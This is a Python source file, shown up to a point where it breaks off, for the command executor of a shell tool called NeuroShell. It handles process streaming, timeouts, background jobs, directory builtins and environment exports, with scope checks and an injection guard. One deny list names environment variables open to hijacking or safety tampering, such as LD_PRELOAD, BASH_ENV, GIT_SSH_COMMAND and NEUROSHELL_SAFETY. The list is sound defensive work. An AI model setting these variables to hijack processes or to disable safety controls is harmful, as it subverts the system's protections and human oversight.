# Copyright (c) 2024-2026 Abneesh Singh. All rights reserved.
# SPDX-License-Identifier: Apache-2.0
"""
NeuroShell Shell Executor — Production Grade
Executes commands with real-time streaming, process lifecycle management,
resource monitoring, async support, job tracking, and undo snapshots.
"""

import os
import platform
import re
import shutil
import signal
import subprocess
import sys
import threading
import time
import uuid

try:
    import psutil
except ImportError:
    psutil = None
from collections.abc import Callable
from dataclasses import dataclass, field
from enum import Enum
from pathlib import Path

# ═══════════════════════════════════════════════════════════
# Data Models
# ═══════════════════════════════════════════════════════════

class ExecutionStatus(Enum):
    """Command execution lifecycle states."""
    PENDING = "pending"
    RUNNING = "running"
    SUCCESS = "success"
    FAILED = "failed"
    TIMEOUT = "timeout"
    CANCELLED = "cancelled"
    BACKGROUND = "background"


@dataclass
class ResourceUsage:
    """Resource consumption metrics for a command."""
    peak_memory_mb: float = 0.0
    cpu_percent: float = 0.0
    io_read_bytes: int = 0
    io_write_bytes: int = 0
    thread_count: int = 1

    @property
    def summary(self) -> str:
        parts = []
        if self.peak_memory_mb > 0:
            parts.append(f"mem={self.peak_memory_mb:.1f}MB")
        if self.cpu_percent > 0:
            parts.append(f"cpu={self.cpu_percent:.0f}%")
        if self.io_read_bytes > 0:
            parts.append(f"read={self._human_size(self.io_read_bytes)}")
        if self.io_write_bytes > 0:
            parts.append(f"write={self._human_size(self.io_write_bytes)}")
        return " | ".join(parts) if parts else "minimal"

    @staticmethod
    def _human_size(nbytes: float) -> str:
        for unit in ("B", "KB", "MB", "GB"):
            if nbytes < 1024:
                return f"{nbytes:.1f}{unit}"
            nbytes /= 1024
        return f"{nbytes:.1f}TB"


@dataclass
class ExecutionResult:
    """Comprehensive result of a command execution."""
    command: str
    exit_code: int
    stdout: str
    stderr: str
    duration_ms: float
    shell: str
    cwd: str
    status: ExecutionStatus = ExecutionStatus.SUCCESS
    timestamp: float = field(default_factory=time.time)
    was_timeout: bool = False
    was_cancelled: bool = False
    pid: int = 0
    resources: ResourceUsage = field(default_factory=ResourceUsage)
    env_snapshot: dict = field(default_factory=dict)

    @property
    def success(self) -> bool:
        return self.exit_code == 0 and self.status == ExecutionStatus.SUCCESS

    @property
    def has_error(self) -> bool:
        return self.exit_code != 0 or bool(self.stderr.strip())

    @property
    def output_preview(self) -> str:
        """First 200 chars of stdout for quick display."""
        text = self.stdout.strip()
        return text[:200] + "..." if len(text) > 200 else text

    @property
    def error_preview(self) -> str:
        """Last 500 chars of stderr for error display."""
        text = self.stderr.strip()
        return text[-500:] if len(text) > 500 else text


@dataclass
class StateSnapshot:
    """File state snapshot for undo support."""
    snapshot_id: str
    command: str
    timestamp: float
    files: dict          # path -> content bytes
    directories_created: list
    cwd: str
    description: str = ""

    @property
    def file_count(self) -> int:
        return len(self.files)

    @property
    def total_bytes(self) -> int:
        return sum(len(v) for v in self.files.values())


@dataclass
class BackgroundJob:
    """A background process being tracked."""
    job_id: str
    command: str
    process: subprocess.Popen
    start_time: float
    output_lines: list = field(default_factory=list)
    error_lines: list = field(default_factory=list)
    _start_mono: float = field(default_factory=time.monotonic, repr=False)

    @property
    def is_running(self) -> bool:
        return self.process.poll() is None

    @property
    def elapsed_s(self) -> float:
        return round(max(0.0, time.monotonic() - self._start_mono), 1)

    @property
    def pid(self) -> int:
        return self.process.pid

    def to_dict(self) -> dict:
        return {
            "job_id": self.job_id,
            "command": self.command,
            "pid": self.pid,
            "running": self.is_running,
            "is_running": self.is_running,
            "elapsed_s": self.elapsed_s,
            "exit_code": self.process.returncode,
        }


# ═══════════════════════════════════════════════════════════
# Shell Executor — Production Engine
# ═══════════════════════════════════════════════════════════

class ShellExecutor:
    """
    Production-grade shell command executor.

    Features:
    - Real-time streaming output with callbacks
    - Configurable timeouts with graceful process termination
    - Ctrl+C signal forwarding and cancellation
    - Resource monitoring (CPU, memory, I/O)
    - Background job tracking
    - File state snapshots for undo
    - Multi-shell support (PowerShell, CMD, Bash, Zsh)
    - cd/pushd/popd directory management
    - Environment variable isolation
    """

    MAX_OUTPUT_BUFFER = 10 * 1024 * 1024   # 10 MB max output capture
    MAX_SNAPSHOT_FILE = 10 * 1024 * 1024    # 10 MB max per-file snapshot
    MAX_SNAPSHOT_TOTAL = 50 * 1024 * 1024   # 50 MB per snapshot, across all targets
    GRACEFUL_KILL_TIMEOUT = 3               # seconds before SIGKILL

    def __init__(self, config):
        self.config = config
        self._state_lock = threading.RLock()
        self._cwd = os.getcwd()
        self._prev_cwd = self._cwd
        self._env = os.environ.copy()
        self._custom_env: dict[str, str] = {}
        self._snapshots: list[StateSnapshot] = []
        self._snapshot_lock = self._state_lock
        self._max_snapshots = getattr(config, "undo_snapshots", 20)
        self._system = platform.system()
        self._dir_stack: list[str] = []

        # Background jobs (synchronized via _state_lock)
        self._jobs_lock = self._state_lock
        self._bg_jobs: dict[str, BackgroundJob] = {}
        self._job_counter = 0
        self._reserved_bg_slots = 0

        # Execution tracking
        self._active_process: subprocess.Popen | None = None
        self._cancelled = False
        self._total_commands = 0
        self._total_duration_ms = 0.0

        # Temp files created by multi-line script wrapping, to clean post-exec
        self._pending_temp_files: list[str] = []

    # ── Properties ────────────────────────────────────────

    @property
    def cwd(self) -> str:
        with self._state_lock:
            return self._cwd

    @property
    def stats(self) -> dict:
        with self._state_lock:
            return {
                "total_commands": self._total_commands,
                "avg_duration_ms": round(
                    self._total_duration_ms / max(1, self._total_commands), 1
                ),
                "active_bg_jobs": sum(1 for j in self._bg_jobs.values() if j.is_running),
                "snapshots": len(self._snapshots),
                "cwd": self._cwd,
            }

    @staticmethod
    def _is_explicit_script_block(command: str) -> bool:
        """Return True only for intentional script blocks (@echo off, shebang), not single-line newline smuggling."""
        stripped = command.lstrip()
        lower = stripped.lower()
        return (
            lower.startswith("@echo off\n")
            or lower.startswith("@echo off\r\n")
            or lower.startswith("@echo on\n")
            or lower.startswith("@echo on\r\n")
            or stripped.startswith("#!/")
        )

    # ── Main Execution ────────────────────────────────────

    def execute(
        self,
        command: str,
        shell: str | None = None,
        timeout: int = 300,
        stream_callback: Callable[[str], None] | None = None,
        capture_snapshot: bool = False,
        snapshot_paths: list[str] | None = None,
        env_overrides: dict[str, str] | None = None,
        stdin_data: str | None = None,
        cancellation_event: threading.Event | None = None,
        allow_background: bool = True,
        allow_multiline: bool = True,
    ) -> ExecutionResult:
        """
        Execute a command with full lifecycle management.

        Args:
            command:          Shell command string to execute
            shell:            Override shell (powershell/cmd/bash/zsh)
            timeout:          Max seconds before timeout (-1 for no limit)
            stream_callback:  Called with each output line in real-time
            capture_snapshot:  Snapshot files before execution for undo
            snapshot_paths:   Files/dirs to snapshot
            env_overrides:    Extra environment variables for this command
            stdin_data:       Data to pipe to stdin
            allow_multiline:  Explicitly allow multiline script blocks
        """
        shell = str(shell or getattr(self.config, "default_shell", None) or self._detect_default_shell())
        start_time = time.monotonic()
        with self._state_lock:
            self._cancelled = False
            self._total_commands += 1
        if not isinstance(command, str) or not command.strip() or "\x00" in command:
            return self._make_error_result("", 1, "Empty or invalid command", start_time, shell)
        if cancellation_event is not None and cancellation_event.is_set():
            return self._make_cancelled_result(command, start_time, shell)

        # Scope applies to persistent builtins and background jobs as well as
        # child processes. Denied commands must not change cwd/environment.
        from core.scope_client import require_scope
        try:
            require_scope('command', command)
        except PermissionError as exc:
            return self._make_error_result(command, 126, str(exc), start_time, shell)

        effective_multiline = bool(allow_multiline) or self._is_explicit_script_block(command)

        # ─── Background job detection ───
        if command.rstrip().endswith("&") and not command.rstrip().endswith("&&"):
            if not allow_background:
                return self._make_error_result(command, 1, "Background jobs are unavailable in this session", start_time, shell)
            return self._launch_background(
                command.rstrip()[:-1].strip(),
                shell,
                allow_multiline=False,
            )

        # ─── Directory change handling ───
        builtin_result = self._handle_builtin(command, start_time, shell)
        if builtin_result is not None:
            return builtin_result

        # ─── Secondary injection guard BEFORE preprocessing (so Base64/temp-file wrappers cannot mask payloads) ───
        raw_injection_error = self._check_injection(command, allow_multiline=effective_multiline, shell=shell)
        if raw_injection_error:
            return self._make_error_result(command, 1, raw_injection_error, start_time, shell)

        # ─── Smart command pre-processing (auto-wrapping) ───
        try:
            rendered_command = self._preprocess_command(command, shell)
        except (OSError, ValueError) as exc:
            self._cleanup_pending_temp_files()
            return self._make_error_result(command, 1, str(exc), start_time, shell)
        if rendered_command != command:
            try:
                require_scope('command', rendered_command)
            except PermissionError as exc:
                self._cleanup_pending_temp_files()
                return self._make_error_result(command, 126, str(exc), start_time, shell)
            injection_error = self._check_injection(
                rendered_command,
                allow_multiline=effective_multiline,
                shell=shell,
            )
            if injection_error:
                self._cleanup_pending_temp_files()
                return self._make_error_result(rendered_command, 1, injection_error, start_time, shell)
        command = rendered_command

        # ─── Pre-execution snapshot ───
        if capture_snapshot and snapshot_paths:
            self._take_snapshot(command, snapshot_paths)

        # ─── Build shell command ───
        try:
            shell_cmd, shell_executable = self._build_shell_command(command, shell)
        except (OSError, ValueError) as exc:
            self._cleanup_pending_temp_files()
            return self._make_error_result(command, 127, str(exc), start_time, shell)

        # ─── Build environment ───
        exec_env = self._build_env(env_overrides)
        exec_cwd = self.cwd

        # ─── Execute ───
        try:
            if cancellation_event is not None and cancellation_event.is_set():
                return self._make_cancelled_result(command, start_time, shell)
            child_stdin: int | None
            if stdin_data is not None:
                child_stdin = subprocess.PIPE
            else:
                try:
                    child_stdin = None if (sys.stdin is not None and sys.stdin.isatty()) else subprocess.DEVNULL
                except Exception:
                    child_stdin = subprocess.DEVNULL
            popen_kwargs: dict = {
                "stdout": subprocess.PIPE,
                "stderr": subprocess.PIPE,
                "stdin": child_stdin,
                "cwd": exec_cwd,
                "env": exec_env,
                "shell": False,
                "text": True,
                "encoding": "utf-8",
                "errors": "replace",
                "bufsize": 1,
                "creationflags": (subprocess.CREATE_NEW_PROCESS_GROUP | subprocess.CREATE_NO_WINDOW) if self._system == "Windows" else 0,
                "start_new_session": (self._system != "Windows"),
            }
            if shell_executable:
                popen_kwargs["executable"] = shell_executable
            process = subprocess.Popen(shell_cmd, **popen_kwargs)
            with self._state_lock:
                self._active_process = process

            # Resource monitoring thread
            resources = ResourceUsage()
            monitor_thread = threading.Thread(
                target=self._monitor_resources,
                args=(process.pid, resources),
                daemon=True,
            )
            monitor_thread.start()

            # Execute with streaming or batch
            result = self._execute_with_streaming(
                process, command, shell, start_time, timeout,
                stream_callback, stdin_data, resources, cancellation_event,
            )
            with self._state_lock:
                self._active_process = None
                self._total_duration_ms += result.duration_ms
            return result

        except FileNotFoundError:
            with self._state_lock:
                self._active_process = None
            return self._make_error_result(
                command, 127, f"Shell not found: {shell}", start_time, shell
            )
        except PermissionError:
            with self._state_lock:
                self._active_process = None
            return self._make_error_result(
                command, 126, f"Permission denied: {command}", start_time, shell
            )
        except Exception as e:
            with self._state_lock:
                self._active_process = None
            return self._make_error_result(
                command, 1, str(e), start_time, shell
            )
        finally:
            self._cleanup_pending_temp_files()

    def _execute_with_streaming(
        self,
        process: subprocess.Popen,
        command: str,
        shell: str,
        start_time: float,
        timeout: int,
        stream_callback: Callable | None,
        stdin_data: str | None,
        resources: ResourceUsage,
        cancellation_event: threading.Event | None = None,
    ) -> ExecutionResult:
        """Drain both pipes concurrently with one deadline and bounded buffers."""
        import queue
        events: queue.Queue[tuple[str, str | None]] = queue.Queue(maxsize=128)
        stopping = threading.Event()
        captured: dict[str, list[str]] = {"stdout": [], "stderr": []}
        used = 0
        truncated = False

        def emit(name: str, value: str | None) -> None:
            while not stopping.is_set():
                try:
                    events.put((name, value), timeout=.05)
                    return
                except queue.Full:
                    continue

        def reader(name: str, pipe) -> None:
            try:
                if pipe is not None:
                    while not stopping.is_set():
                        chunk = pipe.readline(4096)
                        if not chunk:
                            break
                        emit(name, chunk)
            except (OSError, ValueError):
                pass
            finally:
                emit(name, None)

        workers = [threading.Thread(target=reader, args=(name, getattr(process, name)), daemon=True)
                   for name in ("stdout", "stderr")]
        for worker in workers:
            worker.start()

        def write_input() -> None:
            try:
                if process.stdin:
                    process.stdin.write(stdin_data or "")
                    process.stdin.close()
            except (BrokenPipeError, OSError, ValueError):
                pass

        if process.stdin:
            threading.Thread(target=write_input, daemon=True).start()
        mono_start = time.monotonic()
        deadline = (mono_start + timeout) if timeout > 0 else None
        finished = 0
        failure = None
        try:
            while finished < 2 or process.poll() is None:
                if self._cancelled or (cancellation_event is not None and cancellation_event.is_set()):
                    self._terminate_process(process)
                    failure = self._make_cancelled_result(command, mono_start, shell)
                    break
                if deadline is not None and time.monotonic() >= deadline:
                    self._terminate_process(process)
                    failure = self._make_timeout_result(command, timeout, mono_start, shell)
                    break
                try:
                    name, chunk = events.get(timeout=.025)
                except queue.Empty:
                    continue
                if chunk is None:
                    finished += 1
                    continue
                encoded = chunk.encode("utf-8", "replace")
                remaining = max(0, self.MAX_OUTPUT_BUFFER - used)
                accepted = encoded[:remaining].decode("utf-8", "ignore")
                if accepted:
                    captured[name].append(accepted)
                    if stream_callback:
                        stream_callback(accepted.rstrip("\n"))
                used += min(len(encoded), remaining)
                truncated = truncated or len(encoded) > remaining
            if failure is not None:
                failure.stdout = "".join(captured["stdout"])
                failure.stderr = "".join(captured["stderr"]) + (failure.stderr or "")
                return failure
            if truncated:
                captured["stderr"].append("\n[output truncated at configured buffer limit]\n")
            return ExecutionResult(
                command=command, exit_code=process.returncode or 0,
                stdout="".join(captured["stdout"]), stderr="".join(captured["stderr"]),
                duration_ms=round(max(0.0, time.monotonic() - mono_start) * 1000, 1),
                shell=shell, cwd=self.cwd,
                status=ExecutionStatus.SUCCESS if process.returncode == 0 else ExecutionStatus.FAILED,
                pid=process.pid, resources=resources,
            )
        finally:
            stopping.set()
            if process.poll() is None:
                self._terminate_process(process)
            for worker in workers:
                worker.join(timeout=.5)
            for stream in (process.stdin, process.stdout, process.stderr):
                try:
                    if stream is not None:
                        stream.close()
                except (OSError, ValueError):
                    pass

    # ── Process Lifecycle ──────────────────────────────────

    def cancel(self):
        """Cancel the currently running command."""
        with self._state_lock:
            self._cancelled = True
            proc = self._active_process
        if proc and proc.poll() is None:
            self._terminate_process(proc)

    def _terminate_process(self, process: subprocess.Popen):
        """Gracefully terminate a process with escalation to SIGKILL."""
        try:
            killpg = getattr(os, "killpg", None)
            getpgid = getattr(os, "getpgid", None)
            sigkill = getattr(signal, "SIGKILL", None)
            if psutil and process.pid:
                try:
                    parent = psutil.Process(process.pid)
                    children = parent.children(recursive=True)
                    for child in children:
                        try:
                            child.terminate()
                        except (psutil.NoSuchProcess, psutil.AccessDenied):
                            pass
                    parent.terminate()
                    gone, alive = psutil.wait_procs(children + [parent], timeout=self.GRACEFUL_KILL_TIMEOUT)
                    for p in alive:
                        try:
                            p.kill()
                        except (psutil.NoSuchProcess, psutil.AccessDenied):
                            pass
                    if self._system != "Windows" and killpg is not None and getpgid is not None and sigkill is not None:
                        try:
                            killpg(getpgid(process.pid), sigkill)
                        except (ProcessLookupError, OSError):
                            pass
                    try:
                        process.wait(timeout=2)
                    except (subprocess.TimeoutExpired, OSError):
                        pass
                    return
                except (psutil.NoSuchProcess, psutil.AccessDenied):
                    pass

            if self._system == "Windows":
                try:
                    subprocess.run(
                        ["taskkill", "/F", "/T", "/PID", str(process.pid)],
                        capture_output=True,
                        check=False,
                    )
                except Exception:
                    process.terminate()
            else:
                if killpg is not None and getpgid is not None:
                    try:
                        pgid = getpgid(process.pid)
                        killpg(pgid, signal.SIGTERM)
                    except (ProcessLookupError, OSError):
                        process.send_signal(signal.SIGTERM)
                else:
                    process.send_signal(signal.SIGTERM)

            try:
                process.wait(timeout=self.GRACEFUL_KILL_TIMEOUT)
            except subprocess.TimeoutExpired:
                if self._system != "Windows":
                    if killpg is not None and getpgid is not None and sigkill is not None:
                        try:
                            pgid = getpgid(process.pid)
                            killpg(pgid, sigkill)
                        except (ProcessLookupError, OSError):
                            process.kill()
                    else:
                        process.kill()
                else:
                    try:
                        subprocess.run(
                            ["taskkill", "/F", "/T", "/PID", str(process.pid)],
                            capture_output=True,
                            check=False,
                        )
                    except Exception:
                        process.kill()
                process.wait(timeout=2)
        except (ProcessLookupError, OSError):
            pass

    # ── Resource Monitoring ────────────────────────────────

    def _monitor_resources(self, pid: int, resources: ResourceUsage):
        """Monitor resource usage of a process in a background thread."""
        if psutil is None:
            return
        try:
            proc = psutil.Process(pid)
            while proc.is_running() and proc.status() != psutil.STATUS_ZOMBIE:
                try:
                    mem_info = proc.memory_info()
                    resources.peak_memory_mb = max(
                        resources.peak_memory_mb,
                        mem_info.rss / (1024 * 1024),
                    )
                    resources.cpu_percent = proc.cpu_percent(interval=0.1)
                    try:
                        io = proc.io_counters()
                        resources.io_read_bytes = io.read_bytes
                        resources.io_write_bytes = io.write_bytes
                    except (psutil.AccessDenied, AttributeError):
                        pass
                    resources.thread_count = proc.num_threads()
                except (psutil.NoSuchProcess, psutil.ZombieProcess):
                    break
                time.sleep(0.5)
        except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
            pass

    # ── Background Jobs ────────────────────────────────────

    def _launch_background(self, command: str, shell: str, *, allow_multiline: bool = False) -> ExecutionResult:
        """Launch a command in the background with atomic concurrency limits."""
        start_time = time.monotonic()
        from core.scope_client import require_scope
        effective_multiline = bool(allow_multiline) or self._is_explicit_script_block(command)
        try:
            require_scope('command', command)
            injection_error = self._check_injection(command, allow_multiline=effective_multiline, shell=shell)
            if injection_error:
                return self._make_error_result(command, 1, injection_error, start_time, shell)
        except PermissionError as exc:
            return self._make_error_result(command, 126, str(exc), start_time, shell)
        # Reap any finished jobs so file descriptors are not retained
        # by long-running daemons that never call list_jobs().
        self._cleanup_finished_jobs()

        max_jobs = getattr(getattr(self.config, "executor", None), "max_background_jobs", 10)
        slot_reserved = False
        with self._state_lock:
            active_jobs = sum(1 for j in self._bg_jobs.values() if j.process.poll() is None) + self._reserved_bg_slots
            if active_jobs >= max_jobs:
                return ExecutionResult(
                    command=command,
                    exit_code=1,
                    stdout="", shell=shell, cwd=self._cwd,
                    stderr=f"Background job limit reached ({active_jobs}/{max_jobs}). Stop existing jobs first.",
                    duration_ms=0,
                )
            self._reserved_bg_slots += 1
            slot_reserved = True

        try:
            prepared_command = self._preprocess_command(command, shell)
            if prepared_command != command:
                require_scope('command', prepared_command)
                inj_err = self._check_injection(prepared_command, allow_multiline=effective_multiline, shell=shell)
                if inj_err:
                    return self._make_error_result(prepared_command, 1, inj_err, start_time, shell)
            shell_cmd, shell_executable = self._build_shell_command(prepared_command, shell)
            popen_kwargs: dict = {
                "stdin": subprocess.DEVNULL,
                "stdout": subprocess.PIPE,
                "stderr": subprocess.PIPE,
                "cwd": self.cwd,
                "env": self._build_env(),
                "shell": False,
                "text": True,
                "encoding": "utf-8",
                "errors": "replace",
                "creationflags": (subprocess.CREATE_NEW_PROCESS_GROUP | subprocess.CREATE_NO_WINDOW) if self._system == "Windows" else 0,
                "start_new_session": (self._system != "Windows"),
            }
            if shell_executable:
                popen_kwargs["executable"] = shell_executable
            process = subprocess.Popen(shell_cmd, **popen_kwargs)

            with self._state_lock:
                self._job_counter += 1
                job_id = f"bg_{self._job_counter}"
                job = BackgroundJob(
                    job_id=job_id,
                    command=command,
                    process=process,
                    start_time=time.time(),
                    _start_mono=start_time,
                )
                self._bg_jobs[job_id] = job
                if slot_reserved:
                    self._reserved_bg_slots -= 1
                    slot_reserved = False
                temp_files = self._pending_temp_files[:]
                self._pending_temp_files.clear()
                current_cwd = self._cwd

            # Collect output with bounded 10,000-line rolling buffer under state lock
            def _drain(stream, buf):
                if stream is None:
                    return
                try:
                    for line in stream:
                        with self._state_lock:
                            buf.append(line)
                            if len(buf) > 10000:
                                del buf[:1000]
                except (ValueError, OSError):
                    pass  # stream closed
                finally:
                    try:
                        stream.close()
                    except (ValueError, OSError):
                        pass

            threading.Thread(target=_drain, args=(job.process.stdout, job.output_lines), daemon=True).start()
            threading.Thread(target=_drain, args=(job.process.stderr, job.error_lines), daemon=True).start()

            # A background CMD process may not have opened its temporary script
            # yet. Transfer ownership until process exit instead of deleting it
            # as soon as Popen returns.
            if temp_files:
                def cleanup_scripts():
                    process.wait()
                    for path in temp_files:
                        try:
                            Path(path).unlink(missing_ok=True)
                        except OSError:
                            pass
                threading.Thread(target=cleanup_scripts, daemon=True, name='background-script-cleanup').start()

            return ExecutionResult(
                command=command,
                exit_code=0,
                stdout=f"[{job_id}] PID {process.pid} started in background",
                stderr="",
                duration_ms=0,
                shell=shell,
                cwd=current_cwd,
                status=ExecutionStatus.BACKGROUND,
                pid=process.pid,
            )
        except PermissionError as exc:
            return self._make_error_result(command, 126, str(exc), start_time, shell)
        except Exception as e:
            return self._make_error_result(command, 1, str(e), start_time, shell)

        finally:
            if slot_reserved:
                with self._state_lock:
                    self._reserved_bg_slots = max(0, self._reserved_bg_slots - 1)
            self._cleanup_pending_temp_files()

    def list_jobs(self) -> list[dict]:
        """List all background jobs."""
        self._cleanup_finished_jobs()
        with self._state_lock:
            return [job.to_dict() for job in list(self._bg_jobs.values())]

    def kill_job(self, job_id: str) -> bool:
        """Kill a background job."""
        with self._state_lock:
            job = self._bg_jobs.get(job_id)
        if job and job.is_running:
            self._terminate_process(job.process)
            return True
        return False

    def get_job_output(self, job_id: str) -> str | None:
        """Get output from a background job."""
        with self._state_lock:
            job = self._bg_jobs.get(job_id)
            if job:
                return "".join(list(job.output_lines))
        return None

    # Finished jobs are kept this long so the user can still read their output
    _JOB_RETAIN_S = 300

    def _cleanup_finished_jobs(self):
        """Remove finished jobs from tracking and release their pipe FDs."""
        now_mono = time.monotonic()
        now_wall = time.time()
        to_remove = []
        with self._state_lock:
            for jid, job in list(self._bg_jobs.items()):
                elapsed = max(now_mono - job._start_mono, now_wall - job.start_time)
                if not job.is_running and elapsed > self._JOB_RETAIN_S:
                    to_remove.append(jid)
            for jid in to_remove:
                job = self._bg_jobs.pop(jid, None)
                if job is None:
                    continue
                # Close pipes so we don't leak file descriptors
                for stream in (job.process.stdout, job.process.stderr, job.process.stdin):
                    try:
                        if stream is not None:
                            stream.close()
                    except (OSError, ValueError):
                        pass

    # ── Builtins & Directory Management ────────────────────

    def _handle_builtin(self, command: str, start_time: float, shell: str) -> ExecutionResult | None:
        """Handle shell builtins: cd, pushd, popd, export/set."""
        cmd_stripped = command.strip()
        cmd_lower = cmd_stripped.lower()
        from core.shell_syntax import has_shell_operators, shell_name
        dialect = shell_name(shell)
        if has_shell_operators(cmd_stripped, shell=shell):
            return None

        def directory_target(source: str) -> str | None:
            """Parse literal directory arguments in the selected shell's syntax."""
            import shlex

            source = source.strip()
            if dialect in {"powershell", "pwsh"}:
                source = re.sub(r"^-(?:LiteralPath|Path)\s+", "", source, flags=re.I)
                if re.fullmatch(r"'(?:[^']|'')*'", source):
                    return source[1:-1].replace("''", "'")
                if re.fullmatch(r'"[^"$`]*"', source):
                    return source[1:-1]
                if re.fullmatch(r"[^\s'\"$`]+", source) and not source.startswith("-"):
                    return source
            elif dialect == "cmd":
                source = re.sub(r"^/d\s+", "", source, flags=re.I)
                if not any(char in source for char in '%!'):
                    return source[1:-1] if source.startswith('"') and source.endswith('"') else source
            else:
                if source.startswith("-- "):
                    source = source[3:].lstrip()
                # Expressions belong to the shell; single-quoted arguments are literal.
                if not (source.startswith("'") and source.endswith("'")) and any(char in source for char in '$`'):
                    return None
                try:
                    values = shlex.split(source)
                except ValueError:
                    return None
                if len(values) == 1:
                    return values[0]
            return None

        # ─── cd / Set-Location ───
        target = None
        if cmd_lower == "cd -":
            target = self._prev_cwd
        elif cmd_lower.startswith("cd "):
            target = directory_target(cmd_stripped[3:])
        elif dialect in {"powershell", "pwsh"} and cmd_lower.startswith("set-location "):
            target = directory_target(cmd_stripped[13:])
        elif cmd_lower == "cd":
            target = str(Path.home())

        if target is not None:
            return self._handle_cd(command, target, start_time, shell)

        # ─── pushd ───
        if cmd_lower == "pushd" or cmd_lower.startswith("pushd "):
            target = directory_target(cmd_stripped[5:]) if len(cmd_stripped) > 5 else self.cwd
            if target is None:
                return None
            previous = self.cwd
            result = self._handle_cd(command, target, start_time, shell)
            if result.exit_code == 0:
                with self._state_lock:
                    self._dir_stack.append(previous)
            return result

        # ─── popd ───
        if cmd_lower == "popd":
            with self._state_lock:
                target = self._dir_stack[-1] if self._dir_stack else None
            if target is not None:
                result = self._handle_cd(command, target, start_time, shell)
                if result.exit_code == 0:
                    with self._state_lock:
                        if self._dir_stack:
                            self._dir_stack.pop()
                return result
            return self._make_error_result(command, 1, "Directory stack is empty", start_time, shell)

        # ─── export / set env ───
        if ((dialect in {"bash", "sh", "zsh", "dash", "ksh"} and cmd_lower.startswith("export "))
                or (dialect == "cmd" and cmd_lower.startswith("set "))
                or (dialect in {"powershell", "pwsh"} and cmd_lower.startswith("$env:"))):
            return self._handle_env_set(command, start_time, shell)

        return None

    def _handle_cd(self, command: str, target: str, start_time: float, shell: str) -> ExecutionResult:
        """Handle directory change with ~ expansion and validation."""
        try:
            # Shell expressions are left to the interpreter by the caller.
            # Expanding process-global environment here would change literals.
            target = os.path.expanduser(target)

            with self._state_lock:
                current_cwd = self._cwd
            new_path = (Path(current_cwd) / target).resolve()

            if new_path.is_dir():
                with self._state_lock:
                    self._prev_cwd = self._cwd
                    self._cwd = str(new_path)
                    updated_cwd = self._cwd
                # NOTE: Do not call os.chdir here — subprocesses inherit cwd via
                # Popen(cwd=self._cwd). Mutating the process-global cwd races
                # with concurrent execute() calls and breaks job tracking.
                duration = max(0.0, time.monotonic() - start_time) * 1000
                return ExecutionResult(
                    command=command, exit_code=0,
                    stdout=str(new_path), stderr="",
                    duration_ms=round(duration, 1), shell=shell, cwd=updated_cwd,
                    status=ExecutionStatus.SUCCESS,
                )
            else:
                suggestion = ""
                parent = new_path.parent
                if parent.is_dir():
                    matches = [d.name for d in parent.iterdir() if d.is_dir() and d.name.lower().startswith(new_path.name[:3].lower())]
                    if matches:
                        suggestion = f"\nDid you mean: {', '.join(matches[:3])}?"
                return self._make_error_result(
                    command, 1, f"Directory not found: {new_path}{suggestion}", start_time, shell
                )
        except Exception as e:
            return self._make_error_result(command, 1, str(e), start_time, shell)

    _PROTECTED_ENV_VARS = frozenset({
        "PATH", "PYTHONPATH", "PYTHONHOME", "PYTHONSTARTUP", "NODE_OPTIONS",
        "LD_PRELOAD", "LD_AUDIT", "LD_LIBRARY_PATH",
        "DYLD_INSERT_LIBRARIES", "DYLD_LIBRARY_PATH",
        "BASH_ENV", "ENV",
        "HTTP_PROXY", "HTTPS_PROXY", "ALL_PROXY", "NO_PROXY",
        "GIT_SSH_COMMAND", "GIT_CONFIG_PARAMETERS", "GIT_CONFIG_GLOBAL",
        "COMSPEC", "PATHEXT",
        "NEUROSHELL_PYTHON", "NEUROSHELL_SAFETY", "NEUROSHELL_POLICY_PROFILE",
        "NEUROSHELL_USER_ROLE", "NEUROSHELL_AIRGAP",
    })
    _PROTECTED_ENV_PREFIXES = ("NEUROSHELL_MCP_",)

    @classmethod
    def _is_protected_env_var(cls, key: str) -> bool:
        upper = key.strip().upper()
        return (
            upper in cls._PROTECTED_ENV_VARS
            or any(upper.startswith(prefix) for prefix in cls._PROTECTED_ENV_PREFIXES)
        )

    def _handle_env_set(self, command: str, start_time: float, shell: str) -> ExecutionResult:
        """Handle export VAR=value or set VAR=value."""
        try:
            import shlex

            from core.shell_syntax import shell_name
            dialect = shell_name(shell)
            source = command.strip()
            assignment = source[5:] if dialect in {"powershell", "pwsh"} else source[4:] if dialect == "cmd" else source[7:]
            if dialect == "cmd" and assignment.startswith('"') and assignment.endswith('"'):
                assignment = assignment[1:-1]
            if "=" in assignment:
                key, raw = assignment.split("=", 1)
                key = key.strip()
                if not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*", key):
                    raise ValueError("Invalid environment variable name")
                if self._is_protected_env_var(key):
                    raise PermissionError(f"Persistent modification of security-sensitive environment variable '{key}' is blocked")
                if dialect == "cmd":
                    if any(char in raw for char in '%!'):
                        raise ValueError("Use a literal value for persistent environment assignments")
                    value = raw
                elif dialect in {"powershell", "pwsh"}:
                    raw = raw.strip()
                    if raw.startswith("'") and raw.endswith("'"):
                        value = raw[1:-1].replace("''", "'")
                    elif re.fullmatch(r'"[^"$`]*"|[A-Za-z0-9_./\\:-]*', raw):
                        value = raw[1:-1] if raw.startswith('"') else raw
                    else:
                        raise ValueError("Use a literal value for persistent environment assignments")
                else:
                    if not (raw.startswith("'") and raw.endswith("'")) and any(char in raw for char in '$`'):
                        raise ValueError("Use a literal value for persistent environment assignments")
                    values = shlex.split(raw)
                    if len(values) > 1:
                        raise ValueError("Quote an environment value containing spaces")
                    value = values[0] if values else ''
                with self._state_lock:
                    self._env[key] = value
                    self._custom_env[key] = value
                    current_cwd = self._cwd
                return ExecutionResult(
                    command=command, exit_code=0,
                    stdout="", stderr="",
                    duration_ms=round(max(0.0, time.monotonic() - start_time) * 1000, 1),
                    shell=shell, cwd=current_cwd, status=ExecutionStatus.SUCCESS,
                )
            else:
                return self._make_error_result(command, 1, "Invalid syntax. Use: export VAR=value", start_time, shell)
        except Exception as e:
            return self._make_error_result(command, 1, str(e), start_time, shell)

    # ── Smart Command Pre-processing ─────────────────────────

    # CMD built-in commands that don't exist as .exe files
    _CMD_BUILTINS = frozenset({
        "start", "for", "set", "type", "copy", "del", "ren", "rename",
        "mklink", "assoc", "ftype", "echo", "title", "cls", "color",
        "ver", "vol", "path", "prompt", "pause", "call", "if", "goto",
        "shift", "setlocal", "endlocal", "rem", "md", "rd", "rmdir",
        "move", "xcopy", "attrib", "more", "sort", "fc", "comp",
        "replace", "tree", "where", "choice", "timeout",
    })

    # PowerShell cmdlet prefixes (Verb-Noun pattern)
